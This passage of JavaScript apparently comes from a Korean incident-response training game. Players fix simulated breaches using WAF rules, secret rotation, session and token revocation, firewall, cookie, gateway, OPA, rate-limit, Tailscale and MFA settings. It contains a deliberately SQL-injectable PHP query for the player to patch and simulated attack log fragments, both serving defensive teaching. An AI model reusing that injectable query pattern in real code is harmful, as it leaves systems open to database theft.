      if (match === 'all') return true;                          // 모든 요청 차단(정상 포함)
      if (req.sqlish) return pl >= 3;                            // SQL처럼 보이는 정상 입력 → PL3(엄격)에서만 과차단(오탐)
      if (req.sneaky) return match === 'sqli' && pl >= 2;        // 교묘한 변종 → PL2+ 에서 탐지
      if (match === 'sqli') return !!req.sqli;                   // libinjection: 평문+인코딩 탐지
      if (match === 'regex') return !!req.sqli && !req.encoded;  // 정규식: 인코딩/주석 우회에 취약
      return false;
    };
    const decide = req => blocks(req) ? 'block' : 'allow';
    const samples = [
      { attack: true, req: { field: 'query', param: inc.param, sqli: true }, fail: `${inc.endpoint}?${inc.param}= 의 SQLi 요청이 차단되지 않았어요 — 대상=Query·파라미터=${inc.param}·매칭=SQLi·동작=Block 으로 겨냥하세요.` },
      { attack: true, req: { field: 'query', param: inc.param, sqli: true, encoded: true }, fail: `인코딩·주석으로 난독화된 우회 페이로드가 통과했어요 — 정규식 대신 SQLi 시그니처(libinjection)를 쓰세요.` },
      { attack: true, req: { field: 'query', param: inc.param, sneaky: true }, fail: `교묘한 변종 페이로드가 통과했어요 — Paranoia Level을 2 이상으로 올려 변종까지 탐지하세요.` },
      { attack: false, req: { field: 'query', param: inc.param, sqlish: true }, fail: `정상이지만 SQL처럼 보이는 입력(예: 이름 O'Brien)까지 막혔어요 — Paranoia Level이 과도해요(PL2 권장).` },
      { attack: false, req: { field: 'query', param: inc.param }, fail: `정상 요청까지 403으로 막혔어요(오탐) — '모든 요청'이 아니라 SQLi 시그니처로 좁히세요.` },
      { attack: false, req: { field: 'query', param: 'q' }, fail: `관련 없는 정상 요청까지 영향을 받았어요(오탐).` },
    ];
    const res = (M.ir.strict && !irTriaged()) ? { ok: false, msg: '식별이 끝나지 않아 규칙을 엔드포인트에 정확히 겨냥하지 못했어요(로그의 🚨 라인을 먼저 분류).' }
      : irTradeoff(irSimGraded(samples, decide), `적용됨 — ${inc.endpoint}?${inc.param}= 의 SQLi·변종만 403으로 차단되고 정상 트래픽은 통과합니다.`, 'WAF');
    byId('wafOut').innerHTML = `<pre class="ir-rule">${esc(rule)}</pre>` + (res.ok ? `<span class="${res.over ? 'warn' : 'good'}">${res.over ? '⚠️' : '✅'} ${res.msg}</span>` : `<span class="bad">❌ ${res.msg}</span>`);
    if (res.ok) irContain('waf', '🛡️ WAF 차단 적용 — 공격 요청이 막히기 시작했어요', { src: 'wazuh', sev: 'low', k: 'normal', t: `rule 942100 · ModSecurity 활성(PL${pl}) — ${inc.atkIp} 차단 시작(403)` });
  });
}
function irConVault(inc) {
  const sec = inc.secret, decoys = inc.decoySecrets;
  const item = (path, label, real) => `<div class="ir-secret" data-path="${path}" data-real="${real ? 1 : 0}"><code>${path}</code> <span class="ir-slabel">${label}</span> <span class="ir-sact"><button type="button" class="ir-revoke">revoke</button><button type="button" class="ir-rotate">rotate</button></span></div>`;
  irConsoleShell('🔐 Vault 시크릿 관리', irWarn() + `
      <div class="ir-vhint">공격자가 추출 중인 자격증명을 찾아 <b>revoke(폐기) + rotate(교체)</b> 하세요. 엉뚱한 시크릿을 교체하면 피해를 못 막아요.</div>
      ${item(sec.path, 'DB 애플리케이션 계정(' + sec.user + ')', true)}
      ${decoys.map(d => item(d, '관련 없음', false)).join('')}
      <div class="ir-out" id="vaultOut"></div>`);
  byId('sact').querySelectorAll('.ir-secret').forEach(row => {
    const path = row.dataset.path, real = row.dataset.real === '1';
    const st = { rv: false, rt: false };
    const check = () => {
      if (real && st.rv && st.rt) {
        byId('vaultOut').innerHTML = `<pre class="ir-rule">$ vault lease revoke -prefix ${path}\n$ vault write -f ${path}/rotate-root\nSuccess! Rotated. new lease issued.</pre><span class="good">✅ 노출된 DB 자격증명을 폐기·교체했어요 — 공격자가 추출한 값은 이제 무효입니다.</span>`;
        irContain('vault', '🔐 자격증명 회수·로테이션 완료');
      } else if (!real && (st.rv || st.rt)) {
        byId('vaultOut').innerHTML = `<span class="warn">⚠️ 이 시크릿은 이번 침해와 무관해요. 공격자가 추출 중인 건 DB 애플리케이션 계정입니다.</span>`;
      }
    };
    row.querySelector('.ir-revoke').addEventListener('click', () => { st.rv = true; row.classList.add('rv'); check(); });
    row.querySelector('.ir-rotate').addEventListener('click', () => { st.rt = true; row.classList.add('rt'); check(); });
  });
}
function irConCode(inc) {
  const vuln = `<?php\n// gallery.php — 이미지 조회\n$id = $_GET['id'];\n$sql = "SELECT title, image FROM gallery WHERE id=" . $id;\n$res = mysqli_query($conn, $sql);\n?>`;
  irConsoleShell('🧩 Secure coding — gallery.php 수정', irWarn() + `
      <div class="ir-vhint">취약한 쿼리입니다. <b>Prepared Statement(매개변수 바인딩)</b>로 고쳐 근본 원인을 제거하세요. 수정 후 <b>검증·배포</b>.</div>
      <textarea id="codeEdit" class="ir-code" spellcheck="false">${esc(vuln)}</textarea>
      <button type="button" class="ir-apply" id="codeApply">검증·배포</button>
      <div class="ir-out" id="codeOut"></div>`);
  byId('codeApply').addEventListener('click', () => {
    const src = byId('codeEdit').value;
    const sqlLits = (src.match(/(["'])(?:\\.|(?!\1)[^\\])*\1/g) || []).filter(s => /\b(select|insert|update|delete|from|where)\b/i.test(s));
    const hasPrepare = /->\s*prepare\s*\(|mysqli_prepare\s*\(|\bprepare\s*\(/i.test(src);
    const hasPlaceholder = sqlLits.some(s => /\?|:\w+/.test(s)) || /\bwhere\s+id\s*=\s*[?:]/i.test(src);
    const hasBind = /bind_param|bindparam|bind_value|bindvalue|->\s*execute\s*\(|execute\s*\(\s*\[/i.test(src);
    const interpolatedSQL = sqlLits.some(s => s[0] === '"' && /\$\w|\{\s*\$/.test(s));
    const concatSQL = /(["'])(?:\\.|(?!\1)[^\\])*\b(?:select|from|where)\b(?:\\.|(?!\1)[^\\])*\1\s*\.\s*\$/i.test(src)
      || /\$\w+\s*\.\s*(["'])(?:\\.|(?!\1)[^\\])*\b(?:select|from|where)\b/i.test(src);
    const directConcat = interpolatedSQL || concatSQL;
    let msg, ok = false;
    if (!hasPrepare) msg = '<span class="bad">❌ prepare()로 쿼리를 준비해야 해요(매개변수 바인딩). mysqli_prepare 또는 $conn->prepare 사용.</span>';
    else if (!hasPlaceholder) msg = '<span class="bad">❌ SQL 문자열에 값을 넣지 말고 ? 자리표시자를 쓰세요. 예: WHERE id=?</span>';
    else if (!hasBind) msg = '<span class="bad">❌ 값을 bind_param/execute([...])로 바인딩하세요.</span>';
    else if (directConcat) msg = '<span class="bad">❌ 아직 $_GET/$id 를 SQL 문자열에 직접 넣거나 결합하고 있어요 — 쿼리 리터럴에서 변수를 빼고 ? 로 바인딩하세요.</span>';
    else { ok = true; msg = '<span class="good">✅ Prepared Statement 적용 — 입력이 데이터로만 처리되어 주입이 근본적으로 차단됩니다. 배포 완료.</span>'; }
    byId('codeOut').innerHTML = msg;
    if (ok) irContain('code', '🧩 취약 코드 패치 배포 — 주입이 근본 차단됐어요', { src: 'access', sev: 'info', k: 'normal', t: `${inc.atkIp} - - "GET ${inc.endpoint}?${inc.param}=1' AND..." 400 — 쿼리 파라미터화됨, 주입 무효` });
  });
}
function irConSession(inc) {
  const rows = inc.users.map(u => {
    const comp = u.admin;
    const ips = comp ? `${inc.legitIp}, <b class="ir-bad">${inc.atkIp}</b>` : `10.66.1.${rint(20, 60)}`;
    return `<div class="ir-secret" data-u="${u.u}" data-real="${comp ? 1 : 0}"><code>${u.u}${u.admin ? ' ·admin' : ''}</code> <span class="ir-slabel">세션 IP: ${ips}</span> <span class="ir-sact"><button type="button" class="ir-revoke">이 세션 revoke</button><button type="button" class="ir-rotate">모든 세션 로그아웃</button></span></div>`;
  }).join('');
  irConsoleShell('🔑 Keycloak — 활성 세션 관리', irWarn() + `
      <div class="ir-vhint">탈취된 세션을 찾아 <b>강제 로그아웃(logout-all)</b> 또는 <b>revoke</b> 하세요. 같은 세션 ID가 두 IP(내부+외부)에서 쓰이면 하이재킹입니다. 엉뚱한 계정을 로그아웃하면 공격을 못 막아요.</div>
      ${rows}
      <div class="ir-out" id="sessOut"></div>`);
  byId('sact').querySelectorAll('.ir-secret').forEach(row => {
    const user = row.dataset.u, real = row.dataset.real === '1';
    const act = () => {
      if (real) {
        byId('sessOut').innerHTML = `<pre class="ir-rule">$ kcadm.sh update users/-/logout-all -r corp --uusername ${user}\nLogged out all sessions for '${user}'. 탈취 토큰(${inc.sessionId.slice(0, 12)}…) 무효화됨.</pre><span class="good">✅ 탈취된 세션을 강제 만료했어요 — 공격자의 현재 접근이 즉시 끊겼습니다.</span>`;
        irContain('session', '🔑 세션 강제 만료 — 공격자 접근이 끊겼어요', { src: 'wazuh', sev: 'low', k: 'normal', t: `keycloak · ${user} 전체 세션 무효화 — ${inc.atkIp} 재사용 401` });
      } else {
        byId('sessOut').innerHTML = `<span class="warn">⚠️ ${user} 계정은 이번 하이재킹과 무관해요(세션 출발지 정상). 두 IP에서 동시에 쓰이는 관리자 세션을 찾으세요.</span>`;
      }
    };
    row.querySelector('.ir-revoke').addEventListener('click', () => { row.classList.add('rv'); act(); });
    row.querySelector('.ir-rotate').addEventListener('click', () => { row.classList.add('rt'); act(); });
  });
}
function irConFw(inc) {
  irConsoleShell('🧱 방화벽 규칙 (iptables / UFW)', irWarn() + `
      <label class="ir-f">체인 <select id="fwChain"><option value="INPUT">INPUT</option><option value="FORWARD">FORWARD</option></select></label>
      <label class="ir-f">출발지 IP <input id="fwIp" placeholder="예: ${inc.atkIp}" autocomplete="off" spellcheck="false"></label>
      <label class="ir-f">동작 <select id="fwAction"><option value="DROP">DROP(폐기)</option><option value="REJECT">REJECT(거부)</option><option value="LOG">LOG only</option></select></label>
      <button type="button" class="ir-apply" id="fwApply">규칙 적용</button>
      <div class="ir-out" id="fwOut"></div>`);
  byId('fwApply').addEventListener('click', () => {
    const chain = byId('fwChain').value, ipRaw = byId('fwIp').value.trim(), action = byId('fwAction').value;
    const ipNorm = ipRaw.split('/')[0], prefix = ipRaw.indexOf('/') >= 0 ? parseInt(ipRaw.split('/')[1], 10) : 32;
    const rule = `iptables -A ${chain} -s ${ipRaw || '?'} -j ${action}`;
    // 규칙이 특정 src IP에 매치하는지(광범위 prefix는 내부까지 포함)
    const matches = src => { if (!ipRaw) return false; if (/^0\.0\.0\.0$/.test(ipNorm) || prefix < 32) return true; return src === ipNorm; };
    const decide = req => {
      if (action === 'LOG') return 'allow';            // 기록만
      return matches(req.src) ? 'block' : 'allow';
    };
    const samples = [
      { attack: true, req: { src: inc.atkIp }, fail: `공격자 IP(${inc.atkIp}) 트래픽이 차단되지 않았어요 — 그 IP를 DROP/REJECT 로 막으세요(LOG only는 차단이 아닙니다).` },
      { attack: false, req: { src: inc.legitIp }, fail: `내부/정상 IP(${inc.legitIp})까지 끊겼어요 — 광범위 대역(0.0.0.0, /24 등)이나 내부 IP 말고 공격자 단일 IP만 겨냥하세요.` },
    ];
    const res = (M.ir.strict && !irTriaged()) ? { ok: false, msg: '식별이 끝나지 않아 공격자 IP를 특정하지 못했어요(로그의 🚨 라인을 먼저 분류).' }
      : irTradeoff(irSimGraded(samples, decide), `적용됨 — ${inc.atkIp} 만 차단되고 내부/정상 트래픽은 영향받지 않습니다.`, '방화벽');
    byId('fwOut').innerHTML = `<pre class="ir-rule">${esc(rule)}</pre>` + (res.ok ? `<span class="${res.over ? 'warn' : 'good'}">${res.over ? '⚠️' : '✅'} ${res.msg}</span>` : `<span class="bad">❌ ${res.msg}</span>`);
    if (res.ok) irContain('fw', '🧱 방화벽 차단 적용 — 공격자 IP를 막았어요', { src: 'syslog', sev: 'low', k: 'normal', t: `kernel: iptables DROP SRC=${inc.atkIp} — 차단 시작` });
  });
}
function irConCookie(inc) {
  const weak = `# app session cookie 설정 (현재 — 취약)\nSet-Cookie: SESSIONID=${inc.sessionId.slice(0, 8)}...; Path=/\nsession.cookie.samesite = None\nsession.rotate_on_privilege_change = false`;
  irConsoleShell('🍪 쿠키 하드닝 — 세션 쿠키 설정', irWarn() + `
      <div class="ir-vhint">쿠키가 <b>HttpOnly·Secure·SameSite</b> 없이 발급돼 탈취·재사용이 쉬웠어요. 플래그를 추가해 근본 원인을 없애세요(재발급 시 적용).</div>
      <textarea id="ckEdit" class="ir-code" spellcheck="false">${esc(weak)}</textarea>
      <button type="button" class="ir-apply" id="ckApply">검증·배포</button>
      <div class="ir-out" id="ckOut"></div>`);
  byId('ckApply').addEventListener('click', () => {
    const src = byId('ckEdit').value;
    const hasHttpOnly = /httponly/i.test(src);
    const hasSecure = /(^|[;\s=])secure\b/i.test(src) && !/secure\s*=\s*false/i.test(src);
    const sameSiteSL = /samesite\s*[=:]\s*(strict|lax)/i.test(src);
    const sameSiteNone = /samesite\s*[=:]\s*none/i.test(src);
    // 탈취·재사용 벡터별로 플래그가 막아내는지 시뮬레이션. 정상 동일출처 요청은 항상 동작.
    const decide = req => {
      if (req.vector === 'js') return hasHttpOnly ? 'block' : 'allow';               // XSS가 document.cookie 접근
      if (req.vector === 'sniff') return hasSecure ? 'block' : 'allow';              // 평문 전송 스니핑
      if (req.vector === 'xsite') return (sameSiteSL && !sameSiteNone) ? 'block' : 'allow'; // 크로스사이트 전송
      return 'allow';                                                                // legit 동일출처
    };
    const samples = [
      { attack: true, req: { vector: 'js' }, fail: 'HttpOnly 누락 — XSS로 자바스크립트가 쿠키를 탈취할 수 있어요. ; HttpOnly 추가.' },
      { attack: true, req: { vector: 'sniff' }, fail: 'Secure 누락 — 평문(HTTP) 전송 시 스니핑으로 탈취돼요. ; Secure 추가.' },
      { attack: true, req: { vector: 'xsite' }, fail: 'SameSite=None/누락 — 크로스사이트 전송에 악용돼요. SameSite=Strict(또는 Lax)로 바꾸세요.' },
      { attack: false, req: { vector: 'legit' }, fail: '정상 동일출처 세션까지 끊겼어요.' },
    ];
    const res = irSim(samples, decide);
    byId('ckOut').innerHTML = res.ok ? '<span class="good">✅ HttpOnly·Secure·SameSite 적용 — JS 접근·스니핑·크로스사이트 전송이 모두 막히고 정상 세션은 유지됩니다. 배포 완료.</span>' : `<span class="bad">❌ ${res.msg}</span>`;
    if (res.ok) irContain('cookie', '🍪 쿠키 하드닝 배포 — 재탈취가 근본 차단됐어요', { src: 'access', sev: 'info', k: 'normal', t: `app · Set-Cookie 재발급: HttpOnly; Secure; SameSite=Strict — 세션 보호 강화` });
  });
}
function irConToken(inc) {
  const rows = inc.tokens.map(t => {
    const comp = t.real;
    const ip = comp ? `<b class="ir-bad">${inc.atkIp}</b> (외부)` : `10.66.1.${rint(20, 60)} (내부)`;
    const note = comp ? ` · <span class="ir-bad">관리자 API 호출 중</span>` : '';
    return `<div class="ir-secret" data-u="${t.u}" data-real="${comp ? 1 : 0}"><code>${t.u} (role=${t.role})</code> <span class="ir-slabel">출발지: ${ip}${note}</span> <span class="ir-sact"><button type="button" class="ir-revoke">토큰 revoke</button><button type="button" class="ir-rotate">강제 재인증</button></span></div>`;
  }).join('');
  irConsoleShell('🔑 Keycloak — 활성 토큰/세션', irWarn() + `
      <div class="ir-vhint">낮은 권한(role=user) 토큰이 관리자 API를 호출 중이면 그 토큰이 악용되고 있는 거예요. 공격자 토큰을 <b>revoke(무효화)</b>하세요. 역할은 user가 맞는지 확인하고, 엉뚱한 토큰을 무효화하면 공격을 못 막아요.</div>
      ${rows}
      <div class="ir-out" id="tokOut"></div>`);
  byId('sact').querySelectorAll('.ir-secret').forEach(row => {
    const user = row.dataset.u, real = row.dataset.real === '1';
    const act = () => {
      if (real) {
        byId('tokOut').innerHTML = `<pre class="ir-rule">$ kcadm.sh update users/-/revoke -r corp --uusername ${user}\n$ 토큰 ${inc.token.slice(0, 12)}… 무효화 — 세션/리프레시 토큰 폐기\nRevoked. ${inc.atkIp} 재사용 시 401 Unauthorized.</pre><span class="good">✅ 공격자 토큰을 무효화했어요 — 현재 접근이 즉시 끊겼습니다.</span>`;
        irContain('token', '🔑 토큰 revoke — 공격자 접근이 끊겼어요', { src: 'wazuh', sev: 'low', k: 'normal', t: `keycloak · ${user} 토큰 ${inc.token.slice(0, 8)}… 무효화 — ${inc.atkIp} 재사용 401` });
      } else {
        byId('tokOut').innerHTML = `<span class="warn">⚠️ ${user} 토큰은 이번 침해와 무관해요(정상 출발지). 관리자 API를 호출 중인 낮은 권한(role=user) 토큰을 찾으세요.</span>`;
      }
    };
    row.querySelector('.ir-revoke').addEventListener('click', () => { row.classList.add('rv'); act(); });
    row.querySelector('.ir-rotate').addEventListener('click', () => { row.classList.add('rt'); act(); });
  });
}
function irConGateway(inc) {
  irConsoleShell('🚪 API 게이트웨이 — 인가 규칙 (Envoy / nginx)', irWarn() + `
      <label class="ir-f">경로 패턴 <input id="gwPath" placeholder="예: ${inc.adminPath.replace(/\/users$/, '/*')}" autocomplete="off" spellcheck="false"></label>
      <label class="ir-f">필요 역할 <select id="gwRole"><option value="admin">admin</option><option value="user">user</option><option value="any">any(모두 허용)</option></select></label>
      <label class="ir-f">동작 <select id="gwAction"><option value="enforce">Enforce(역할 미달 거부)</option><option value="denyall">Deny all(전부 차단)</option><option value="log">Log only</option></select></label>
      <button type="button" class="ir-apply" id="gwApply">규칙 적용</button>
      <div class="ir-out" id="gwOut"></div>`);
  byId('gwApply').addEventListener('click', () => {
    const path = byId('gwPath').value.trim(), role = byId('gwRole').value, action = byId('gwAction').value;
    const rule = `# envoy rbac\nroute: { prefix: "${path || '/'}" }\nrequire_role: "${role}"\non_mismatch: ${action === 'enforce' ? '403' : action === 'denyall' ? 'deny' : 'allow(log)'}`;
    // 경로 패턴이 요청 경로를 덮는지(접두 매칭, /* 와일드카드)
    const covers = reqPath => { if (!path) return false; const base = path.replace(/\*+$/, ''); return reqPath === path || reqPath.indexOf(base) === 0; };
    const decide = req => {
      if (!covers(req.path)) return 'allow';                 // 규칙 미적용 경로는 통과
      if (action === 'log') return 'allow';                   // 기록만, 미차단
      if (action === 'denyall') return 'block';               // 역할 무관 전부 차단
      if (role === 'any') return 'allow';                     // 모두 허용 = 사실상 미보호
      return req.role === role ? 'allow' : 'block';           // enforce: 역할 일치만 통과
    };
    const samples = [
      { attack: true, req: { path: inc.adminPath, role: 'user' }, fail: `일반 사용자 토큰이 ${inc.adminPath} 에 그대로 접근해요 — 그 경로를 덮는 패턴에 role=admin·Enforce 로 막으세요.` },
      { attack: false, req: { path: inc.adminPath, role: 'admin' }, fail: `관리자의 정상 ${inc.adminPath} 접근까지 막혔어요(가용성 저하) — Deny all 대신 role=admin Enforce 로.` },
      { attack: false, req: { path: '/api/users/own', role: 'user' }, fail: `일반 사용자의 정상 API까지 막혔어요(오탐) — 패턴을 관리자 경로로만 좁히세요.` },
    ];
    const res = (M.ir.strict && !irTriaged()) ? { ok: false, msg: '식별이 끝나지 않아 경로를 정확히 겨냥하지 못했어요(로그의 🚨 라인을 먼저 분류).' }
      : irTradeoff(irSimGraded(samples, decide), `적용됨 — ${inc.adminPath} 는 role=admin 토큰만 통과하고, 일반 사용자의 다른 API는 정상 동작합니다.`, '게이트웨이');
    byId('gwOut').innerHTML = `<pre class="ir-rule">${esc(rule)}</pre>` + (res.ok ? `<span class="${res.over ? 'warn' : 'good'}">${res.over ? '⚠️' : '✅'} ${res.msg}</span>` : `<span class="bad">❌ ${res.msg}</span>`);
    if (res.ok) irContain('gateway', '🚪 게이트웨이 인가 강제 — 관리자 경로를 역할로 막았어요', { src: 'access', sev: 'low', k: 'normal', t: `${inc.atkIp} - - "GET ${inc.adminPath} HTTP/1.1" 403 — gateway rbac(role=admin) 차단` });
  });
}
function irConOpa(inc) {
  const vuln = `package authz\n\n# 현재 정책 — 결함: 모든 요청을 허용\ndefault allow = true\n\n# TODO: 인가 로직(역할·소유권 검증) 추가 필요`;
  irConsoleShell('📜 OPA Rego 정책 수정 — authz.rego', irWarn() + `
      <div class="ir-vhint"><b>default allow = true</b> 라 인가가 사실상 없습니다. <b>기본 거부(default allow = false)</b> + 역할/소유권 검증으로 고쳐 근본 원인을 없애세요. 예) 관리자 경로는 <code>input.user.role == "admin"</code>, 사용자 리소스는 소유자만.<br>헬퍼 규칙·집합 멤버십·배열 반복도 쓸 수 있어요: <code>is_admin { input.user.role == "admin" }</code> · <code>input.user.role in {"admin"}</code> · <code>input.user.groups[_] == "admin"</code> · <code>some i; input.path[i] == "admin"</code> · <code>not input.user.banned</code>. 그룹 클레임(groups)에 admin이 있는 감사자도 허용해야 합니다.</div>
      <textarea id="opaEdit" class="ir-code" spellcheck="false">${esc(vuln)}</textarea>
      <button type="button" class="ir-apply" id="opaApply">검증·배포</button>
      <div class="ir-out" id="opaOut"></div>`);
  byId('opaApply').addEventListener('click', () => {
    const src = byId('opaEdit').value;
    // 작성한 Rego 정책을 6개 샘플 요청(관리자·일반·소유자·IDOR·미인증·그룹 멤버십)으로 실제 평가
    const res = regoValidate(src);
    if (res.fp) M.ir.fp++;
    byId('opaOut').innerHTML = res.ok
      ? '<span class="good">✅ 6개 샘플 요청 전부 올바른 결정 — 관리자·admin 그룹만 /api/admin, 소유자만 자기 리소스, IDOR·미인증은 거부, 정상 요청은 허용. 정책 배포 완료.</span>'
      : `<span class="${res.fp ? 'bad' : 'bad'}">❌ ${res.msg}</span>`;
    if (res.ok) irContain('opa', '📜 OPA 정책 패치 배포 — 인가가 근본적으로 복구됐어요', { src: 'syslog', sev: 'info', k: 'normal', t: `opa · 정책 리로드 — default deny 적용, ${inc.attacker}(role=user) → ${inc.adminPath} 403 denied` });
  });
}
function irConCloudflare(inc) {
  irConsoleShell('☁️ Cloudflare — Rate limiting + 봇 관리', irWarn() + `
      <div class="ir-vhint">봇넷이 <b>${inc.loginPath}</b> 에 분산 대량 요청 중이에요. 로그인 엔드포인트에 <b>IP당 분당 요청 수</b>를 제한하고 봇 챌린지를 켜세요. 0이나 전체 차단은 정상 사용자까지 막아 오탐이 돼요.</div>
      <label class="ir-f">대상 경로 <input id="cfPath" placeholder="예: ${inc.loginPath}" autocomplete="off" spellcheck="false"></label>
      <label class="ir-f">임계값 (IP당 분당 요청) <input id="cfRate" type="number" placeholder="예: 10" autocomplete="off"></label>
      <label class="ir-f">봇 관리 <select id="cfBot"><option value="challenge">Managed Challenge(켜기)</option><option value="off">Off</option></select></label>
      <button type="button" class="ir-apply" id="cfApply">규칙 적용</button>
      <div class="ir-out" id="cfOut"></div>`);
  byId('cfApply').addEventListener('click', () => {
    const path = byId('cfPath').value.trim(), rate = parseInt(byId('cfRate').value, 10), bot = byId('cfBot').value;
    const rule = `{ "match": { "request": { "url_path": "${path || '/'}" } },\n  "rate_limit": { "requests_per_period": ${Number.isFinite(rate) ? rate : '?'}, "period": 60, "action": "${rate === 0 ? 'block_all' : 'managed_challenge'}" },\n  "bot_management": "${bot}" }`;
    if (!Number.isFinite(rate)) { byId('cfOut').innerHTML = `<pre class="ir-rule">${esc(rule)}</pre><span class="warn">❌ 임계값(IP당 분당 요청 수)을 숫자로 입력하세요(예: 10).</span>`; return; }
    const covers = reqPath => /login|auth/.test(path) && reqPath.indexOf(path.replace(/\*+$/, '')) === 0;
    // req: { path, rpm(분당 요청수), bot(자동화 여부) }
    const decide = req => {
      if (!covers(req.path)) return 'allow';
      if (rate <= 0) return 'block';                     // 전부 차단 → 정상도 막힘
      if (req.bot && bot === 'challenge') return 'block'; // 봇 챌린지
      if (req.rpm > rate) return 'block';                 // 임계 초과 버스트
      return 'allow';
    };
    const samples = [
      { attack: true, req: { path: inc.loginPath, rpm: 600, bot: false }, fail: `단일 IP의 대량 로그인 폭주(분당 600회)가 억제되지 않았어요 — 임계값이 너무 높아요(지금 ${rate}). 분당 5~60로 낮추세요.` },
      { attack: true, req: { path: inc.loginPath, rpm: 4, bot: true }, fail: `저속 분산 자동화 봇이 통과했어요 — 봇 관리(Managed Challenge)를 켜 자동화 요청을 걸러내세요.` },
      { attack: false, req: { path: inc.loginPath, rpm: 3, bot: false }, fail: `정상 사용자의 로그인(분당 3회)까지 막혔어요(오탐) — 임계값 0/전체 차단 대신 5~60로.` },
      { attack: false, req: { path: inc.loginPath, rpm: 4, bot: false }, fail: `정상 사용자의 연속 로그인(분당 4회)까지 막혔어요 — 임계값이 과도하게 낮아요(권장 5~60).` },
    ];
    const res = (M.ir.strict && !irTriaged()) ? { ok: false, msg: '식별이 끝나지 않아 로그인 경로를 정확히 겨냥하지 못했어요(로그의 🚨 라인을 먼저 분류).' }
      : irTradeoff(irSimGraded(samples, decide), `적용됨 — ${inc.loginPath} 가 IP당 분당 ${rate}회로 제한되고 봇 챌린지가 자동화 요청을 거르며, 정상 사용자는 통과합니다.`, 'Rate limit');
    byId('cfOut').innerHTML = `<pre class="ir-rule">${esc(rule)}</pre>` + (res.ok ? `<span class="${res.over ? 'warn' : 'good'}">${res.over ? '⚠️' : '✅'} ${res.msg}</span>` : `<span class="bad">❌ ${res.msg}</span>`);
    if (res.ok) irContain('cf', '☁️ Cloudflare Rate limit·봇 차단 적용 — 폭주를 억제했어요', { src: 'access', sev: 'low', k: 'normal', t: `cloudflare · rate_limit ${inc.loginPath} 활성 — 봇 다수 429/challenge` });
  });
}
function irConTailscale(inc) {
  irConsoleShell('🔗 Tailscale — 제로트러스트 (노출 서비스 비공개화)', irWarn() + `
      <div class="ir-vhint">내부 관리 패널 <b>:${inc.svcPort}${inc.svcPath}</b> 이 인터넷에 공개돼 있어요. <b>공개 ingress를 제거</b>하고 tailnet 전용으로 바꾼 뒤, <b>ACL</b>로 admin 그룹만 접근하게 하세요.</div>
      <label class="ir-f">공개 노출(ingress) <select id="tsIngress"><option value="remove">제거(tailnet 전용)</option><option value="keep">유지(공개)</option></select></label>
      <label class="ir-f">ACL 허용 대상 <select id="tsAcl"><option value="admin">group:admin 만</option><option value="any">any(모두)</option></select></label>
      <button type="button" class="ir-apply" id="tsApply">적용</button>
      <div class="ir-out" id="tsOut"></div>`);
  byId('tsApply').addEventListener('click', () => {
    const ingress = byId('tsIngress').value, acl = byId('tsAcl').value;
    const rule = `# tailscale ACL\n"acls": [\n  { "action": "accept", "src": ["group:${acl === 'admin' ? 'admin' : 'autogroup:internet'}"], "dst": ["tag:internal-admin:${inc.svcPort}"] }\n],\n"ingress": ${ingress === 'remove' ? '"tailnet-only"' : '"public"'}`;
    let msg, ok = false;
    if (ingress !== 'remove') msg = `<span class="bad">❌ 공개 ingress를 유지하면 외부에서 계속 접근할 수 있어요 — tailnet 전용으로 제거하세요.</span>`;
    else if (acl !== 'admin') msg = `<span class="warn">⚠️ ACL이 any면 tailnet 안의 누구나 접근해요. group:admin 으로 좁히세요.</span>`;
    else { ok = true; msg = `<span class="good">✅ 적용됨 — :${inc.svcPort}${inc.svcPath} 공개 노출을 제거하고 tailnet(group:admin)만 접근하도록 했어요. 외부 스캔이 차단됩니다.</span>`; }
    byId('tsOut').innerHTML = `<pre class="ir-rule">${esc(rule)}</pre>${msg}`;
    if (ok) irContain('ts', '🔗 Tailscale 비공개화 — 노출 서비스를 닫았어요', { src: 'syslog', sev: 'low', k: 'normal', t: `tailscale · ${inc.svcHost}:${inc.svcPort}${inc.svcPath} public ingress 제거 — tailnet 전용(ACL: admin)` });
  });
}
function irConMfa(inc) {
  irConsoleShell('🔐 Keycloak — MFA 강제 + 무차별 대입 보호', irWarn() + `
      <div class="ir-vhint">스터핑의 근본 원인은 "비밀번호만으로 로그인" 이에요. <b>MFA(OTP)를 필수</b>로 걸고, <b>무차별 대입 보호(계정 잠금)</b>를 켜세요. 둘 다 적용해야 근본 차단됩니다.</div>
      <label class="ir-f">MFA(OTP) <select id="mfaOtp"><option value="required">Required(필수)</option><option value="off">사용 안 함</option></select></label>
      <label class="ir-f">무차별 대입 보호 <select id="mfaLock"><option value="on">On(N회 실패 시 계정 잠금)</option><option value="off">Off</option></select></label>
      <label class="ir-f">잠금 임계값 (N회 실패) <input id="mfaLockN" type="number" placeholder="권장 5~10 (비우면 기본값)" autocomplete="off"></label>
      <button type="button" class="ir-apply" id="mfaApply">realm 정책 적용</button>
      <div class="ir-out" id="mfaOut"></div>`);
  byId('mfaApply').addEventListener('click', () => {
    const otp = byId('mfaOtp').value, lock = byId('mfaLock').value;
    const lockN = byId('mfaLockN').value.trim() === '' ? null : parseInt(byId('mfaLockN').value, 10);
    const rule = `$ kcadm.sh update realms/corp -s 'bruteForceProtected=${lock === 'on'}' -s 'failureFactor=${lockN == null ? 5 : lockN}' -s 'otpPolicyType=totp'\n$ kcadm.sh update authentication/required-actions/CONFIGURE_TOTP -s 'defaultAction=${otp === 'required'}'`;
    let msg, ok = false, over = false;
    if (otp !== 'required') msg = `<span class="bad">❌ MFA가 필수가 아니면 유출 비밀번호만으로 로그인돼요 — OTP를 Required로 강제하세요.</span>`;
    else if (lock !== 'on') msg = `<span class="warn">⚠️ 무차별 대입 보호(계정 잠금)도 켜야 반복 시도를 늦춰요. On으로 바꾸세요.</span>`;
    else if (lockN != null && lockN <= 2) {
      // 잠금 임계값 과도하게 낮음 → 오타 몇 번에 정상 사용자가 잠김(셀프 DoS)
      ok = true; over = true;
      const hit = M.diff.key === 'hard' ? 28 : M.diff.key === 'normal' ? 15 : 8;
      if (M.diff.key === 'hard') { ok = false; }
      irAvailHit(hit, `⚠️ 잠금 임계값 과도(${lockN}회) — 정상 사용자가 오타로 대량 잠김(셀프 DoS), 가용성 -${hit}%`);
      msg = M.diff.key === 'hard'
        ? `<span class="bad">❌ 잠금 임계값이 너무 낮아(${lockN}회) 정상 사용자가 대거 잠겼어요(가용성 급락) — 5~10회로 완화해 재시도하세요.</span>`
        : `<span class="warn">⚠️ 스터핑은 막았지만 잠금 임계값이 낮아(${lockN}회) 정상 사용자 일부가 잠겼어요(가용성 저하) — 5~10회 권장.</span>`;
